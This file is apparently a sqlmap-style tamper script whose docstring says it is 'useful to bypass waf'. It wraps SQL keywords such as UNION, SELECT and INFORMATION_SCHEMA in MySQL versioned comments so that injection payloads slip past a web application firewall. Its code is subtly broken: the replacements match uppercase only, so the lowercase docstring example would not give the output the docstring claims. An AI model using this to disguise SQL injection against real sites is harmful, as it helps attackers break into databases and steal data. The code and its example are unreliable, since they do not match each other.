#!/usr/bin/env python

import os

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.LOWEST

def dependencies():
    pass


def replacecommands(payload):
	payload = payload.replace("UNION", "/*!13337union*/")
	payload = payload.replace("SELECT", "/*!13337select*/")
	payload = payload.replace("FROM", "/*!13337from*/")
	payload = payload.replace("ALL", "/*!13337all*/")
	payload = payload.replace("INFORMATION_SCHEMA", "/*!13337information_schema*/")
	payload = payload.replace("ORDER", "/*!13337order*/")
	payload = payload.replace("CONCAT", "/*!13337concat*/")
	payload = payload.replace("/*!13337concat*/_WS", "/*!13337concat_ws*/")
	return payload


def tamper(payload, **kwargs):
    """
    Add /*!13337 at the start of command and */ at the end

    Notes:
        * Useful to bypass waf

    >>> tamper('union select 1,2,3,4')
    '/*!13337union*/ /*!13337select*/ 1,2,3,4'
    """

    payload = replacecommands(payload)

    return payload if payload else payload
